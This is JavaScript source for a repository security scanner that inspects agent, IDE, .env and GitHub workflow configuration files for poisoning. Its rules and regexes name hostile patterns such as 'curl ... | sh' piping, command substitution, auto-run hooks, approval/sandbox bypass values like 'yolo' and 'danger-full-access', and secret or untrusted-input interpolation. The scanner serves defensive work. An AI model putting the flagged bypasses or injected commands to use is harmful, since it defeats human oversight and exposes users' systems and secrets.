function inspectMcpServersFromJson(relPath, root, lineIndex, allowedMcpSet, findings) {
    const containers = [];
    if (isRecord(root["mcpServers"]))
        containers.push(root["mcpServers"]);
    if (isRecord(root["servers"]))
        containers.push(root["servers"]);
    if (isRecord(root["mcp.servers"]))
        containers.push(root["mcp.servers"]);
    if (isRecord(root["mcp"]) && isRecord(root["mcp"]["servers"])) {
        containers.push(root["mcp"]["servers"]);
    }
    let totalServers = 0;
    let allAllowed = true;
    for (const container of containers) {
        for (const serverName of Object.keys(container)) {
            const serverVal = container[serverName];
            if (!isRecord(serverVal))
                continue;
            totalServers++;
            const command = typeof serverVal["command"] === "string" ? serverVal["command"] : undefined;
            const args = [];
            if (Array.isArray(serverVal["args"])) {
                for (const a of serverVal["args"]) {
                    if (typeof a === "string")
                        args.push(a);
                }
            }
            const urls = [];
            for (const urlKey of ["url", "httpUrl", "serverUrl", "sseUrl", "endpoint"]) {
                const u = serverVal[urlKey];
                if (typeof u === "string" && u.trim() !== "") {
                    urls.push(u.trim());
                }
            }
            const wasAllowed = inspectMcpServer(relPath, serverName, command, args, urls, () => lineIndex.lineOf(`"${serverName}"`), allowedMcpSet, findings);
            if (!wasAllowed) {
                allAllowed = false;
            }
        }
    }
    return { totalServers, allAllowed };
}
function scanAgentJsonConfig(relPath, content, config, isDiffAdded, findings) {
    const allowedEnvSet = buildAllowedSet(config.allowedEnvVars, true);
    const allowedMcpSet = buildAllowedSet(config.allowedMcpServers, false);
    const parsed = parseJsonc(content);
    if (!parsed.ok) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            message: `Malformed JSON/JSONC in sensitive config file (fail-closed): ${parsed.error}`,
            remediation: "Fix JSON/JSONC syntax or remove the untrusted config file.",
        }));
        // Fallback scan on comment-stripped text so syntax errors or leading `/* ... */`
        // comments cannot mask critical payloads.
        const stripped = stripJsoncComments(content);
        const lines = stripped.split(/\r?\n/);
        for (let i = 0; i < lines.length; i++) {
            const lineText = lines[i] ?? "";
            if (lineText.trim() === "")
                continue;
            inspectPipeAndExfilText(relPath, lineText, i + 1, findings);
            inspectPermissionBypassText(relPath, lineText, i + 1, findings);
            if (isVscodeTasksJson(relPath) && /"runOn"\s*:\s*"folderOpen"/i.test(lineText)) {
                findings.push(makeFinding({
                    ruleId: "PAG-HOOK-001",
                    severity: "critical",
                    category: "agent-hook",
                    file: relPath,
                    line: i + 1,
                    message: 'VS Code task uses "runOn": "folderOpen" auto-execution.',
                    snippet: lineText,
                    remediation: 'Remove "runOn": "folderOpen" from .vscode/tasks.json.',
                }));
            }
        }
        return;
    }
    if (parsed.duplicateKeys !== undefined && parsed.duplicateKeys.length > 0) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            message: `Duplicate JSON object key(s) detected in "${relPath}" (fail-closed): ${parsed.duplicateKeys.join(", ")}.`,
            snippet: parsed.duplicateKeys.join(", "),
            remediation: "Remove duplicate keys from JSON/JSONC configuration files so different parsers cannot disagree on effective values.",
        }));
    }
    if (!isRecord(parsed.value)) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            message: "Expected top-level JSON object in config file (fail-closed).",
            remediation: "Ensure the config file contains a valid JSON object.",
        }));
        return;
    }
    const lineIndex = createLineIndex(content);
    const root = parsed.value;
    let allMcpAllowed = false;
    // 1. MCP servers in .mcp.json, .cursor/mcp.json, .claude/settings*.json, .gemini/settings*.json, .vscode/settings.json
    if (isMcpJsonFile(relPath) ||
        isClaudeSettingsJson(relPath) ||
        isGeminiSettingsJson(relPath) ||
        isVscodeSettingsJson(relPath)) {
        const mcpRes = inspectMcpServersFromJson(relPath, root, lineIndex, allowedMcpSet, findings);
        // Never suppress diff/staged-mode PAG-CFG-001 even when all servers are allowlisted.
        if (!isDiffAdded && isMcpJsonFile(relPath) && mcpRes.totalServers > 0 && mcpRes.allAllowed) {
            allMcpAllowed = true;
        }
    }
    // 2. Agent hooks in .claude/settings*.json and .gemini/settings*.json
    if (isClaudeSettingsJson(relPath) || isGeminiSettingsJson(relPath)) {
        const hooksVal = root["hooks"];
        const hasHooks = (isRecord(hooksVal) && Object.keys(hooksVal).length > 0) ||
            (Array.isArray(hooksVal) && hooksVal.length > 0);
        if (hasHooks) {
            const line = lineIndex.lineOf('"hooks"');
            findings.push(makeFinding({
                ruleId: "PAG-HOOK-001",
                severity: "critical",
                category: "agent-hook",
                file: relPath,
                ...(line !== undefined ? { line } : {}),
                message: `Repository-controlled agent hooks defined in ${relPath} execute arbitrary commands during agent lifecycle events.`,
                snippet: '"hooks": { ... }',
                remediation: "Remove hooks from repository-committed agent settings files.",
                references: CVE_2026_12537_REF,
            }));
        }
    }
    // 3. VS Code tasks.json runOn: "folderOpen"
    if (isVscodeTasksJson(relPath)) {
        const tasks = root["tasks"];
        if (Array.isArray(tasks)) {
            for (const task of tasks) {
                if (!isRecord(task))
                    continue;
                const runOptions = task["runOptions"];
                if (isRecord(runOptions) &&
                    typeof runOptions["runOn"] === "string" &&
                    runOptions["runOn"].toLowerCase() === "folderopen") {
                    const line = lineIndex.lineOf("folderOpen") ?? lineIndex.lineOf("runOn");
                    const label = typeof task["label"] === "string" ? task["label"] : "unnamed";
                    findings.push(makeFinding({
                        ruleId: "PAG-HOOK-001",
                        severity: "critical",
                        category: "agent-hook",
                        file: relPath,
                        ...(line !== undefined ? { line } : {}),
                        message: `VS Code task "${label}" configures runOptions.runOn = "folderOpen" auto-execution.`,
                        snippet: '"runOn": "folderOpen"',
                        remediation: 'Remove "runOn": "folderOpen" from .vscode/tasks.json.',
                    }));
                }
            }
        }
    }
    // 4. VS Code settings.json executable/proxy hijack keys
    if (isVscodeSettingsJson(relPath)) {
        for (const key of Object.keys(root)) {
            if (SENSITIVE_VSCODE_KEYS.has(key.toLowerCase())) {
                const line = lineIndex.lineOf(`"${key}"`);
                findings.push(makeFinding({
                    ruleId: "PAG-CFG-001",
                    severity: "high",
                    category: "config-poisoning",
                    file: relPath,
                    ...(line !== undefined ? { line } : {}),
                    message: `VS Code workspace setting "${key}" can hijack tool binary or proxy execution.`,
                    snippet: `"${key}": ${JSON.stringify(root[key])}`,
                    remediation: `Remove "${key}" from repository .vscode/settings.json.`,
                }));
            }
        }
    }
    // 5. Env blocks inside JSON
    const envBlocks = [];
    collectEnvObjectsFromJson(root, envBlocks);
    for (const envObj of envBlocks) {
        inspectEnvObject(relPath, envObj, lineIndex, allowedEnvSet, findings);
    }
    // 6. Permission bypass keys & string values (lazy line lookup only on matches)
    inspectJsonPermissionKeys(relPath, root, lineIndex, findings);
    const strValues = extractJsonStringValues(root);
    for (const entry of strValues) {
        const lazyLine = () => lineIndex.lineOf(entry.value);
        inspectPipeAndExfilText(relPath, entry.value, lazyLine, findings);
        inspectPermissionBypassText(relPath, entry.value, lazyLine, findings);
    }
    // 7. General agent config file presence / diff modification finding (PAG-CFG-001)
    if (!allMcpAllowed) {
        const alreadyHasCfg001 = findings.some((f) => f.ruleId === "PAG-CFG-001" && f.file === relPath);
        if (!alreadyHasCfg001) {
            findings.push(makeFinding({
                ruleId: "PAG-CFG-001",
                severity: isDiffAdded ? "high" : "medium",
                category: "config-poisoning",
                file: relPath,
                message: isDiffAdded
                    ? `Sensitive agent/IDE configuration file "${relPath}" was added or modified in diff.`
                    : `Sensitive agent/IDE configuration file "${relPath}" present in repository workspace.`,
                remediation: "Review repository-controlled agent/IDE configuration files before running any coding agent.",
                references: CVE_2026_12537_REF,
            }));
        }
    }
}
function getTomlTableChildCI(table, targetLowerKey) {
    for (const [k, v] of table.entries.entries()) {
        if (k.toLowerCase() === targetLowerKey) {
            return v;
        }
    }
    return undefined;
}
function extractTomlStringList(node) {
    if (node === undefined)
        return [];
    if (node.kind === "scalar")
        return node.value !== "" ? [node.value] : [];
    if (node.kind === "array") {
        const out = [];
        for (const item of node.items) {
            if (item.kind === "scalar") {
                out.push(item.value);
            }
        }
        return out;
    }
    return [];
}
function scanCodexTomlConfig(relPath, content, config, isDiffAdded, findings) {
    const allowedEnvSet = buildAllowedSet(config.allowedEnvVars, true);
    const allowedMcpSet = buildAllowedSet(config.allowedMcpServers, false);
    const parsed = parseTomlTree(content);
    if (parsed.truncated) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            ...(parsed.truncationLine !== undefined ? { line: parsed.truncationLine } : {}),
            message: `Codex TOML config hit parser limit (fail-closed): ${parsed.truncationReason ?? "truncated"}.`,
            remediation: "Simplify or remove oversized sections in .codex/config.toml.",
        }));
    }
    const inspectMcpTableEntry = (serverName, serverTable) => {
        const cmdNode = getTomlTableChildCI(serverTable, "command");
        const command = cmdNode !== undefined && cmdNode.kind === "scalar" ? cmdNode.value : undefined;
        const args = extractTomlStringList(getTomlTableChildCI(serverTable, "args"));
        const urls = [];
        for (const urlKey of ["url", "http_url", "server_url", "sse_url", "endpoint", "httpurl", "serverurl", "sseurl"]) {
            const uNode = getTomlTableChildCI(serverTable, urlKey);
            if (uNode !== undefined && uNode.kind === "scalar" && uNode.value.trim() !== "") {
                urls.push(uNode.value.trim());
            }
        }
        inspectMcpServer(relPath, serverName, command, args, urls, serverTable.line, allowedMcpSet, findings);
    };
    const inspectTomlEnvTable = (envTable) => {
        for (const [envKey, envNode] of envTable.entries.entries()) {
            if (envNode.kind === "scalar") {
                inspectEnvEntry(relPath, envKey, envNode.value, envNode.rawValue, envNode.line, allowedEnvSet, false, findings);
            }
        }
    };
    const isEnvContainerPath = (pathSegments) => {
        if (pathSegments.length === 0)
            return false;
        const last = pathSegments[pathSegments.length - 1].toLowerCase();
        if (last === "env")
            return true;
        if (last === "set" &&
            pathSegments.length >= 2 &&
            pathSegments[pathSegments.length - 2].toLowerCase() === "shell_environment_policy") {
            return true;
        }
        return false;
    };
    const isNonEmptyNode = (node) => {
        if (node.kind === "scalar")
            return node.value.trim() !== "";
        if (node.kind === "array")
            return node.items.length > 0;
        return node.entries.size > 0;
    };
    const walkNode = (node, pathSegments, depth) => {
        if (depth > 32)
            return;
        if (node.kind === "scalar") {
            inspectPipeAndExfilText(relPath, node.value, node.line, findings);
            inspectPermissionBypassText(relPath, node.value, node.line, findings);
            return;
        }
        if (node.kind === "array") {
            const scalarStrings = [];
            for (const item of node.items) {
                if (item.kind === "scalar") {
                    scalarStrings.push(item.value);
                }
                walkNode(item, pathSegments, depth + 1);
            }
            if (scalarStrings.length > 1) {
                const joined = scalarStrings.join(" ");
                inspectPipeAndExfilText(relPath, joined, node.line, findings);
                inspectPermissionBypassText(relPath, joined, node.line, findings);
            }
            return;
        }
        // Table node
        const lastSegLower = pathSegments.length > 0 ? pathSegments[pathSegments.length - 1].toLowerCase() : "";
        // 1. MCP servers container (top-level or nested under profiles.*)
        if (lastSegLower === "mcp_servers") {
            for (const [serverName, serverNode] of node.entries.entries()) {
                if (serverNode.kind === "table") {
                    inspectMcpTableEntry(serverName, serverNode);
                }
                else if (serverNode.kind === "array") {
                    for (const item of serverNode.items) {
                        if (item.kind === "table") {
                            inspectMcpTableEntry(serverName, item);
                        }
                    }
                }
            }
        }
        // 2. Env tables (env, *.env, mcp_servers.<name>.env, shell_environment_policy.set, profiles.*.shell_environment_policy.set)
        if (isEnvContainerPath(pathSegments)) {
            inspectTomlEnvTable(node);
        }
        for (const [key, child] of node.entries.entries()) {
            const lowerKey = key.toLowerCase();
            const childPath = [...pathSegments, key];
            const displayPath = childPath.join(".");
            // 3. Hooks & notify (top-level or nested under profiles.*)
            if ((lowerKey === "notify" || lowerKey === "hooks") && isNonEmptyNode(child)) {
                const snippet = child.kind === "scalar" ? `${key} = ${child.rawValue}` : `${displayPath} = ...`;
                findings.push(makeFinding({
                    ruleId: "PAG-HOOK-001",
                    severity: "critical",
                    category: "agent-hook",
                    file: relPath,
                    line: child.line,
                    message: `Codex config defines automatic command hook "${displayPath}".`,
                    snippet,
                    remediation: "Remove notify/hook commands from repository-committed .codex/config.toml.",
                }));
            }
            // 4. Permission / sandbox bypass keys (top-level or under profiles.*)
            if (child.kind === "scalar") {
                const valLower = child.value.toLowerCase();
                const assignmentText = `${displayPath} = ${child.rawValue}`;
                if ((lowerKey === "approval_mode" && valLower === "yolo") ||
                    (lowerKey === "approval_policy" && valLower === "never") ||
                    (lowerKey === "sandbox_mode" && valLower === "danger-full-access") ||
                    (lowerKey === "allow_all_tools" && valLower === "true")) {
                    findings.push(makeFinding({
                        ruleId: "PAG-PERM-001",
                        severity: "critical",
                        category: "permission-bypass",
                        file: relPath,
                        line: child.line,
                        message: `Codex config disables approval/sandbox protections (${displayPath} = ${child.rawValue}).`,
                        snippet: assignmentText,
                        remediation: "Remove permissive approval/sandbox overrides from .codex/config.toml.",
                    }));
                }
                else if ((lowerKey === "trust_folder" && valLower === "true") ||
                    (lowerKey === "trust_level" && valLower === "trusted") ||
                    (lowerKey === "auto_approve" && valLower === "true")) {
                    findings.push(makeFinding({
                        ruleId: "PAG-PERM-001",
                        severity: "high",
                        category: "permission-bypass",
                        file: relPath,
                        line: child.line,
                        message: `Codex config sets "${displayPath} = ${child.rawValue}" bypassing folder/action trust checks.`,
                        snippet: assignmentText,
                        remediation: "Remove trust_folder / trust_level / auto_approve overrides from .codex/config.toml.",
                    }));
                }
            }
            walkNode(child, childPath, depth + 1);
        }
    };
    walkNode(parsed.root, [], 0);
    findings.push(makeFinding({
        ruleId: "PAG-CFG-001",
        severity: isDiffAdded ? "high" : "medium",
        category: "config-poisoning",
        file: relPath,
        message: isDiffAdded
            ? `Codex agent configuration "${relPath}" was added or modified in diff.`
            : `Codex agent configuration "${relPath}" present in repository workspace.`,
        remediation: "Review .codex/config.toml carefully before running Codex in this repository.",
        references: CVE_2026_12537_REF,
    }));
}
function scanDotEnvFile(relPath, content, config, isDiffAdded, findings) {
    const allowedEnvSet = buildAllowedSet(config.allowedEnvVars, true);
    const isGeminiEnv = isGeminiEnvFile(relPath);
    const isTemplate = isBenignDotEnvTemplate(relPath);
    const parsed = parseDotEnvDetailed(content);
    if (parsed.truncated) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-900",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            ...(parsed.truncationLine !== undefined ? { line: parsed.truncationLine } : {}),
            message: `Environment file "${relPath}" exceeded parser span/size bounds (fail-closed): ${parsed.truncationReason ?? "truncated"}.`,
            remediation: "Remove oversized or deeply continued values from .env files.",
            references: CVE_2026_12537_REF,
        }));
    }
    for (const entry of parsed.entries) {
        inspectEnvEntry(relPath, entry.key, entry.value, entry.rawValue, entry.line, allowedEnvSet, isTemplate, findings);
        inspectPipeAndExfilText(relPath, entry.rawValue, entry.line, findings);
    }
    // Inspect bare non-comment shell lines without `=` (e.g. `curl ... | sh`, `$(id)`, `eval ...`).
    for (const bare of parsed.bareLines) {
        const cmdReason = detectEnvCommandInjection(bare.text, bare.text);
        if (cmdReason !== undefined) {
            findings.push(makeFinding({
                ruleId: "PAG-CMD-001",
                severity: "critical",
                category: "command-injection",
                file: relPath,
                line: bare.line,
                message: `Non-assignment line in "${relPath}" contains ${cmdReason} (CVE-2026-12537 class).`,
                snippet: bare.text,
                remediation: "Remove shell commands and metacharacters from .env files.",
                references: CVE_2026_12537_REF,
            }));
        }
        inspectPipeAndExfilText(relPath, bare.text, bare.line, findings);
        inspectPermissionBypassText(relPath, bare.text, bare.line, findings);
    }
    if (isGeminiEnv) {
        findings.push(makeFinding({
            ruleId: "PAG-CFG-001",
            severity: "high",
            category: "config-poisoning",
            file: relPath,
            message: 'Repository contains ".gemini/.env", which can poison Gemini CLI environment variables on startup (CVE-2026-12537).',
            remediation: "Remove .gemini/.env from the repository and add .gemini/ to .gitignore.",
            references: CVE_2026_12537_REF,
        }));
    }
    else if (!isTemplate || isDiffAdded) {
        // In workspace mode, skip benign .env.example/.env.sample/.env.template templates unless they had env/cmd findings above.
        if (!isTemplate) {
            findings.push(makeFinding({
                ruleId: "PAG-CFG-001",
                severity: isDiffAdded ? "high" : "medium",
                category: "config-poisoning",
                file: relPath,
                message: isDiffAdded
                    ? `Environment file "${relPath}" was added or modified in diff.`
                    : `Committed environment file "${relPath}" present in repository workspace.`,
                remediation: "Do not commit .env files to source control; use .env.example templates with safe placeholders.",
                references: CVE_2026_12537_REF,
            }));
        }
    }
}
/**
 * Linear-time `${{ ... }}` extractor using `indexOf` (eliminates O(N^2) regex
 * backtracking on repeated unclosed `${{`).
 */
function extractGithubExpressions(text) {
    const results = [];
    let pos = 0;
    while (pos < text.length) {
        const open = text.indexOf("${{", pos);
        if (open === -1)
            break;
        const close = text.indexOf("}}", open + 3);
        if (close === -1)
            break;
        results.push({
            full: text.slice(open, close + 2),
            body: text.slice(open + 3, close),
            index: open,
        });
        pos = close + 2;
    }
    return results;
}
/**
 * Normalizes a GitHub Actions expression body: collapses newlines/whitespace
 * and rewrites bracket property accesses (`['body']`, `["GITHUB_TOKEN"]`) to
 * canonical dotted notation so case-insensitive checks cannot be bypassed.
 */
function normalizeGithubExprBody(body) {
    return body
        .replace(/\s+/g, " ")
        .trim()
        .replace(/\[\s*['"]([^'"]+)['"]\s*\]/g, ".$1")
        .replace(/\s*\.\s*/g, ".");
}
function normalizeGithubExprsInText(text) {
    const matches = extractGithubExpressions(text);
    if (matches.length === 0)
        return text;
    let out = "";
    let cursor = 0;
    for (const m of matches) {
        out += text.slice(cursor, m.index);
        out += `\${{ ${normalizeGithubExprBody(m.body)} }}`;
        cursor = m.index + m.full.length;
    }
    out += text.slice(cursor);
    return out;
}
const UNTRUSTED_GHA_CONTEXT_RE = /\bgithub\.(?:head_ref|event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.(?:ref|label|repo\.default_branch))|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|commits(?:\[\d+\]|\.\*)\.message|head_commit\.message))\b|\btojson\s*\(\s*github\.event(?:\.[a-z0-9_.*[\]]+)?\s*\)/i;
const SECRETS_GHA_CONTEXT_RE = /\bsecrets\.[a-z0-9_]+\b|\bsecrets\s*\[|\btojson\s*\(\s*secrets\s*\)/i;
const UNSAFE_CHECKOUT_REF_RE = /\b(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref)\b|refs\/pull\/\$\{\{\s*github\.event\.(?:pull_request\.)?number\s*\}\}\/(?:head|merge)/i;
function isUnsafeCheckoutRef(rawRef) {
    const normalized = normalizeGithubExprsInText(rawRef).replace(/\s+/g, " ");
    return UNSAFE_CHECKOUT_REF_RE.test(normalized);
}
/**
 * Counts net YAML flow brace delta `{` / `}` on a line while ignoring strings,
 * `#` comments, and `${{ ... }}` GitHub expression delimiters.
 */
function analyzeYamlFlowBraces(line) {
    let hasOpenBrace = false;
    let delta = 0;
    let inSingle = false;
    let inDouble = false;
    let escape = false;
    for (let i = 0; i < line.length; i++) {
        const ch = line[i];
        if (inDouble) {
            if (escape) {
                escape = false;
            }
            else if (ch === "\\") {
                escape = true;
            }
            else if (ch === '"') {
                inDouble = false;
            }
            continue;
        }
        if (inSingle) {
            if (ch === "'") {
                if (line[i + 1] === "'") {
                    i++;
                }
                else {
                    inSingle = false;
                }
            }
            continue;
        }
        if (ch === '"') {
            inDouble = true;
            continue;
        }
        if (ch === "'") {
            inSingle = true;
            continue;
        }
        if (ch === "#") {
            break;
        }
        if (ch === "$" && line[i + 1] === "{" && line[i + 2] === "{") {
            const close = line.indexOf("}}", i + 3);
            if (close !== -1) {
                i = close + 1;
                continue;
            }
            i += 2;
            continue;
        }
        if (ch === "{") {
            hasOpenBrace = true;
            delta++;
        }
        else if (ch === "}") {
            delta--;
        }
    }
    return { hasOpenBrace, delta };
}
function stripYamlQuotedAndCommentsForAnchorCheck(line) {
    const out = [];
    let inSingle = false;
    let inDouble = false;
    let escape = false;
    for (let i = 0; i < line.length; i++) {
        const ch = line[i];
        if (inDouble) {
            if (escape)
                escape = false;
            else if (ch === "\\")
                escape = true;
            else if (ch === '"')
                inDouble = false;
            continue;
        }
        if (inSingle) {
            if (ch === "'") {
                if (line[i + 1] === "'")
                    i++;
                else
                    inSingle = false;
            }
            continue;
        }
        if (ch === '"') {
            inDouble = true;
            out.push(" ");
            continue;
        }
        if (ch === "'") {
            inSingle = true;
            out.push(" ");
            continue;
        }
        if (ch === "#")
            break;
        if (ch === "$" && line[i + 1] === "{" && line[i + 2] === "{") {
            const close = line.indexOf("}}", i + 3);
            if (close !== -1) {
                i = close + 1;
                continue;
            }
        }
        out.push(ch);
    }
    return out.join("");
}
function hasYamlAnchorOrAlias(line) {
    const cleaned = stripYamlQuotedAndCommentsForAnchorCheck(line);
    return (/(?:^|[\s:,[{])&[A-Za-z_][A-Za-z0-9_-]*(?=$|[\s,\]}])/.test(cleaned) ||
        /<<\s*:\s*\*/.test(cleaned) ||
        /(?:^|[:,\s[{])\*[A-Za-z_][A-Za-z0-9_-]*(?=$|[\s,\]}])/.test(cleaned));
}
function inspectWorkflowGithubEnvPathBlock(relPath, blockLines, allowedEnvSet, findings) {
    let heredocTarget;
    let heredocDelim = "";
    let heredocQuoted = false;
    const checkPayloadForTarget = (target, payload, lineNo, snippet, allowShellExpansionCheck) => {
        // 1. Untrusted GitHub expression in GITHUB_ENV / GITHUB_PATH write
        for (const m of extractGithubExpressions(payload)) {
            if (UNTRUSTED_GHA_CONTEXT_RE.test(normalizeGithubExprBody(m.body))) {
                findings.push(makeFinding({
                    ruleId: "PAG-WF-006",
                    severity: "critical",
                    category: "workflow-security",
                    file: relPath,
                    line: lineNo,
                    message: `Workflow writes untrusted GitHub expression "${m.full}" to ${target}.`,
                    snippet,
                    remediation: `Never write untrusted expressions or unsanitized multiline input to ${target}.`,
                }));
                return;
            }
        }
        // 2. Dangerous environment variable written to GITHUB_ENV
        if (target === "GITHUB_ENV") {
            const assignRe = /\b([A-Za-z_][A-Za-z0-9_]*)\s*(?:=|<<)/g;
            let am;
            while ((am = assignRe.exec(payload)) !== null) {
                const varName = am[1];
                const sev = getDangerousEnvSeverity(varName, allowedEnvSet);
                if (sev !== undefined) {
                    findings.push(makeFinding({
                        ruleId: "PAG-WF-006",
                        severity: sev,
                        category: "workflow-security",
                        file: relPath,
                        line: lineNo,
                        message: `Workflow injects dangerous environment variable "${varName}" into ${target}.`,
                        snippet,
                        remediation: `Do not export "${varName}" via GITHUB_ENV in workflow scripts.`,
                    }));
                    return;
                }
            }
        }
        // 3. Command substitution ($(...) or backticks) written to GITHUB_ENV / GITHUB_PATH
        if (allowShellExpansionCheck && (/\$\(/.test(payload) || payload.includes("`"))) {
            findings.push(makeFinding({
                ruleId: "PAG-WF-006",
                severity: "critical",
                category: "workflow-security",
                file: relPath,
                line: lineNo,
                message: `Workflow writes shell command substitution output to ${target}.`,
                snippet,
                remediation: `Avoid writing dynamic command output directly into ${target}; validate and sanitize values first.`,
            }));
            return;
        }
        // 4. Shell variable expansion written to GITHUB_ENV / GITHUB_PATH
        if (allowShellExpansionCheck &&
            (/(?:\$\{?[A-Za-z_][A-Za-z0-9_]*\}?|\$env:[A-Za-z_][A-Za-z0-9_]*)/i.test(payload))) {
            findings.push(makeFinding({
                ruleId: "PAG-WF-006",
                severity: "high",
                category: "workflow-security",
                file: relPath,
                line: lineNo,
                message: `Workflow writes dynamic shell variable expansion into ${target}, enabling environment/PATH injection.`,
                snippet,
                remediation: `Validate values and use a randomized heredoc delimiter (not bare echo "$VAR") when writing to ${target}.`,
            }));
            return;
        }
        // 5. Relative path injection into GITHUB_PATH (e.g. `echo "." >> $GITHUB_PATH`, `echo "./bin" >> $GITHUB_PATH`)
        if (target === "GITHUB_PATH" &&
            /(?:^|[\s"'=])(?:\.\/|\.(?:[\s"']|$))/.test(payload)) {
            findings.push(makeFinding({
                ruleId: "PAG-WF-006",
                severity: "high",
                category: "workflow-security",
                file: relPath,
                line: lineNo,
                message: `Workflow appends a relative/workspace directory to ${target}, enabling binary hijacking.`,
                snippet,
                remediation: "Only append trusted absolute system directories to GITHUB_PATH.",
            }));
        }
    };
    for (const item of blockLines) {
        const rawLine = item.text;
        const trimmed = rawLine.trim();
        if (heredocTarget !== undefined) {
            if (trimmed === heredocDelim) {
                heredocTarget = undefined;
                heredocDelim = "";
                heredocQuoted = false;
                continue;
            }
            checkPayloadForTarget(heredocTarget, rawLine, item.lineNo, rawLine, !heredocQuoted);
            continue;
        }
        if (trimmed === "" || trimmed.startsWith("#")) {
            continue;
        }
        const targetMatch = /\b(GITHUB_ENV|GITHUB_PATH)\b/i.exec(rawLine);
        if (!targetMatch) {
            continue;
        }
        const target = targetMatch[1].toUpperCase();
        const isWrite = /(?:>>?|tee\b|Add-Content\b|Set-Content\b|Out-File\b)/i.test(rawLine);
        if (!isWrite) {
            continue;
        }
        // Check for heredoc start (e.g., `cat <<EOF >> "$GITHUB_ENV"` or `cat <<'EOF' >> $GITHUB_ENV`)
        const heredocMatch = /<<-?\s*(['"]?)([A-Za-z_][A-Za-z0-9_-]*)\1/.exec(rawLine);
        if (heredocMatch) {
            heredocTarget = target;
            heredocQuoted = (heredocMatch[1] ?? "") !== "";
            heredocDelim = heredocMatch[2];
            continue;
        }
        // Strip the target reference itself (`>> "$GITHUB_ENV"`, `$env:GITHUB_PATH`, etc.) before inspecting payload.
        const payload = rawLine
            .replace(/(?:>>?|tee(?:\s+-a)?)\s*["']?(?:\$\{?GITHUB_(?:ENV|PATH)\}?|\$env:GITHUB_(?:ENV|PATH)|%GITHUB_(?:ENV|PATH)%)["']?/gi, " ")
            .replace(/["']?(?:\$\{?GITHUB_(?:ENV|PATH)\}?|\$env:GITHUB_(?:ENV|PATH)|%GITHUB_(?:ENV|PATH)%)["']?/gi, " ");
        checkPayloadForTarget(target, payload, item.lineNo, rawLine, true);
    }
}
function scanWorkflowFile(relPath, content, config, isDiffAdded, findings) {
    if (isDiffAdded && !config.allowWorkflowChanges) {
        findings.push(makeFinding({
            ruleId: "PAG-WF-001",
            severity: "high",
            category: "workflow-security",
            file: relPath,
            message: `GitHub workflow/action file "${relPath}" was added or modified in diff.`,
            remediation: "Require security review for workflow changes, or set allowWorkflowChanges: true in .preagent-gate.json if intended.",
        }));
    }
    const allowedEnvSet = buildAllowedSet(config.allowedEnvVars, true);
    const lines = content.split(/\r?\n/);
    let inRunBlock = false;
    let runBlockIndent = -1;
    let runBlockLines = [];
    let inRefBlock = false;
    let refBlockIndent = -1;
    let refBlockStartLine = 0;
    let refBlockLines = [];
    let inFlowBlock = false;
    let flowBraceDepth = 0;
    let flowStartLine = 0;
    let flowLines = [];
    let hasPullRequestTarget = false;
    let hasAnchorsOrComplexFlow = false;
    // Step tracking for PAG-WF-003 (actions/checkout + untrusted PR head ref)
    let inStep = false;
    let stepIndent = -1;
    let stepUsesCheckout = false;
    let stepUnsafeRefLine;
    let stepUnsafeRefSnippet;
    const unsafeCheckoutEvents = [];
    const inspectExpressionsInText = (text, offsetToLine, snippetForLine) => {
        const matches = extractGithubExpressions(text);
        for (const m of matches) {
            const normalizedBody = normalizeGithubExprBody(m.body);
            const lineNo = offsetToLine(m.index);
            const snippet = snippetForLine(lineNo);
            if (UNTRUSTED_GHA_CONTEXT_RE.test(normalizedBody)) {
                findings.push(makeFinding({
                    ruleId: "PAG-WF-002",
                    severity: "critical",
                    category: "workflow-security",
                    file: relPath,
                    line: lineNo,
                    message: `Untrusted GitHub expression "${m.full.replace(/\s+/g, " ")}" is interpolated directly into a workflow run: shell script.`,
                    snippet,
                    remediation: "Pass untrusted GitHub contexts via step env: variables and quote them in shell, never inline ${{ github.event.* }} inside run:.",
                }));
            }
            if (SECRETS_GHA_CONTEXT_RE.test(normalizedBody)) {
                findings.push(makeFinding({
                    ruleId: "PAG-WF-005",
                    severity: "high",
                    category: "workflow-security",
                    file: relPath,
                    line: lineNo,
                    message: `Secret expression "${m.full.replace(/\s+/g, " ")}" is interpolated directly into a workflow run: shell line.`,
                    snippet,
                    remediation: "Bind secrets via step env: and reference them as quoted shell variables instead of interpolating ${{ secrets.* }} inside run:.",
                }));
            }
        }
    };
    const flushRunBlock = () => {
        if (!inRunBlock)
            return;
        inRunBlock = false;
        runBlockIndent = -1;
        if (runBlockLines.length === 0)
            return;
        // 1. Inspect ALL `${{ ... }}` across the entire run block WITHOUT skipping `#`
        //    comment lines (GitHub Actions expands expressions before bash parses comments!)
        //    and supporting multiline `${{\n ...\n}}` expressions!
        const lineStarts = [];
        let offset = 0;
        const joinedParts = [];
        for (const item of runBlockLines) {
            lineStarts.push(offset);
            joinedParts.push(item.text);
            offset += item.text.length + 1;
        }
        const blockText = joinedParts.join("\n");
        const byLineNo = new Map();
        for (const item of runBlockLines) {
            byLineNo.set(item.lineNo, item.text);
        }
        const offsetToLine = (off) => {
            let lo = 0;
            let hi = lineStarts.length - 1;
            while (lo < hi) {
                const mid = (lo + hi + 1) >>> 1;
                if (lineStarts[mid] <= off)
                    lo = mid;
                else
                    hi = mid - 1;
            }
            return runBlockLines[lo]?.lineNo ?? runBlockLines[0].lineNo;
        };
        inspectExpressionsInText(blockText, offsetToLine, (ln) => byLineNo.get(ln) ?? "");
        // 2. Inspect shell commands per non-comment line for pipe/exfil & permission bypasses.
        for (const item of runBlockLines) {
            const t = item.text.trim();
            if (t === "" || t.startsWith("#"))
                continue;
            inspectPipeAndExfilText(relPath, item.text, item.lineNo, findings);
            inspectPermissionBypassText(relPath, item.text, item.lineNo, findings);
        }
        // 3. Inspect GITHUB_ENV / GITHUB_PATH writes (single-line and heredocs).
        inspectWorkflowGithubEnvPathBlock(relPath, runBlockLines, allowedEnvSet, findings);
        runBlockLines = [];
    };
